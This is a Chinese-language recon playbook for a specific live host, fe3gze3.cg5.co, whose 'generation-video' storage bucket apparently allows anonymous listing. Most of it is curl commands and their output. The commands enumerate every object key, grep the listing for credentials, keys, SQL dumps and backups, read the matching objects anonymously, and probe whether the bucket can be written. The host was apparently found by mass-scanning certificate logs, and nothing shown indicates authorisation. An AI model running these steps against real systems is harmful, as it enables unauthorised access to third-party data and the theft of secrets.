# cg5.co 域族视频桶前端 fe3gze3.cg5.co 匿名 ListBucket

## 结论
`fe3gze3.cg5.co`（A 记录 34.107.228.82，GCP）是桶 `generation-video` 的前端主机。
对其根路径发一次不带任何凭据的普通 GET，直接返回完整的 `ListBucketResult` XML
（263748 字节），桶名与全部对象键（含 `tmp/image/20260506/...`）匿名可枚举。

该暴露面与已被 Cloudflare 封死的 wallet API 面无关，属该域族独立的对象存储暴露面。

## 前置
- 无。匿名、无 Cookie、无 Authorization、无任何 Token。
- 只需知道桶前端主机名；本机有系统代理时 curl 必须 `--noproxy '*'`，否则回包可能被代理改写或落到别的边缘。

## 1. 一发定性

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -o list.xml -w 'HTTP %{http_code} %{size_download}B\n' \
  https://fe3gze3.cg5.co/
head -c 300 list.xml
```

实测：

```
HTTP/2 200
content-length: 263748
<?xml version="1.0" encoding="UTF-8"?><ListBucketResult><Name>generation-video</Name>...
```

判据：`HTTP 200` + body 为 `<?xml ...?><ListBucketResult><Name><桶名></Name>`。
本例桶名 `generation-video`，翻页标记 `<NextMarker>tmp/image/20260506/...</NextMarker>`。

## 2. 阴性对照（必做，否则 200 可能是站点兜底页）

```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  https://fe3gze3.cg5.co/zz-nope-771
```

实测：`404 127`。

判定：随机路径 404/127B 与根路径 200/263748B 完全不同 → 200 是真实的桶列举响应。
若随机路径也返回 200 且字节数与首页一致，则是 catch-all，本结论不成立。

## 3. 划清暴露面

```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  https://fe3gze3.cg5.co/static/official.ef326b96dd431aa78a7e82.js
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  https://fe3gze3.cg5.co/v1/sys/myInfo
```

实测：`403 334` / `404 127`。

结论：桶根对外开（ListBucket），但桶内已知脚本路径取不到（403）、API 路径不存在（404）。
暴露面限定在 `ListBucket` + 已知键读取，不是整站静态托管。

## 4. 全量枚举与定向取目录

```bash
# V2 列举（若返回 <ListBucketResult> 即为放行）
curl -sk --noproxy '*' "https://fe3gze3.cg5.co/?list-type=2&max-keys=1000" -o p1.xml

# 按前缀收窄
curl -sk --noproxy '*' "https://fe3gze3.cg5.co/?list-type=2&max-keys=1000&prefix=tmp/image/" -o p2.xml

# 翻页：NextContinuationToken 当 continuation-token，直到 IsTruncated=false
```

在清单里 grep 高价值键：`backup/`、`config`、`.json`、`.key`、`.pem`、`.sql`、`upload/`、`export/`。
命中后用「已知键匿名直读」逐条 `GET https://fe3gze3.cg5.co/<key>` 验证可读性。

## 5. 写入边界（可选，只读优先）

匿名 `PUT` 一个随机探针键，返回 `403 AccessDenied` 即桶不可写，随后停止。
不要对任何真实键做 DELETE。

## 失败常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 根路径 200 但 body 是 HTML 首页 | 站点 catch-all / SPA 兜底 | 做第 2 步阴性对照，判负 |
| 根路径 403 AccessDenied | 桶只开 GetObject 未开 ListBucket | 改走已知键直读，判据看对象 GET |
| 拿到别的租户/代理错误页 | 本机系统代理改写了请求 | 一律 `--noproxy '*'`；必要时 `--resolve` 打源站 IP |
| 主机名 404/无响应 | 该主机不是桶前端 | 从页面资源 URL 首段、证书 SAN、同域族 CT 主机名反推 |

## 溯源
- 发现途径：意图 #5280 的 CT 全量主机名批量探测，命中同域族裸露的桶前端主机。
- DNS：`fe3gze3.cg5.co` → `34.107.228.82`（GCP），非 Cloudflare、非 CDN 前置。